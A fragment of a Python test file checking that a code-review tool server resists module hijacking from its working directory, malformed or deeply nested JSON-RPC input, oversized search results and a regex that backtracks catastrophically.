    spec.write_text(json.dumps({"repo": change.repo, "commits": commits, "record": str(record)}))
    hostile = tmp_path / "hostile"
    (hostile / "pantheon").mkdir(parents=True)
    for name in ("json.py", "pantheon/__init__.py"):
        (hostile / name).write_text("raise SystemExit('hijacked')\n")
    lines = [b"junk", b"[]", b"[" * 100_000]
    for n, tool in enumerate(("diff", "list"), 1):
        lines.append(json.dumps({"id": n, "method": "tools/call", "params": {"name": tool}}).encode())
    done = subprocess.run(
        ["/usr/bin/env", "-i", sys.executable, "-I", reviewtools.__file__, str(spec)],
        input=b"\n".join(lines) + b"\n",
        cwd=hostile,
        capture_output=True,
        check=True,
    )
    replies = [json.loads(line) for line in done.stdout.splitlines()]
    assert [r["id"] for r in replies] == [1, 2] and not any(r["result"].get("isError") for r in replies)
    assert len(record.read_text().splitlines()) == 2


def test_a_search_with_huge_results_stays_small(repo) -> None:
    job = {"repo": str(repo.path), "pattern": "x", "ignore_case": False, "context": 0}
    # The path is on every line of the answer. It is only a name here, because macOS can't store one this long.
    job["files"] = [("d" * 1000 + "/f.txt", _blob(repo, b"x\n" * 400_000).decode())]
    found, finished = reviewtools._run_search(job)
    assert finished and len(found) < reviewtools.MAX_SEARCH_CHARS + 5000 and "too many matches" in found


def test_a_search_ends_even_if_the_tools_are_gone(repo, monkeypatch) -> None:
    job = {"repo": str(repo.path), "pattern": "(a+)+$", "ignore_case": False, "context": 0}
    job["files"] = [("a", _blob(repo, b"a" * 40 + b"b\n").decode())]
    code = "from pantheon import reviewtools as r; r.SEARCH_TIMEOUT = -4; r.main(['--search'])"
    done = subprocess.run([sys.executable, "-c", code], input=json.dumps(job).encode(), timeout=20, check=False)
    assert done.returncode == -14
